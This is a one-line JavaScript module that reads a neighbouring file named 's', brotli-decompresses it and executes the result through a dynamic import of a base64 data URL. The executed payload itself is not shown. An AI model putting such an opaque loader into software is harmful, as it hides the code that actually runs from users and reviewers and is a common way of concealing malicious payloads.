import{readFileSync as r}from'fs';import{brotliDecompressSync as d}from'zlib';await import('data:text/javascript;base64,'+d(r(new URL('s',import.meta.url))).toString('base64'))
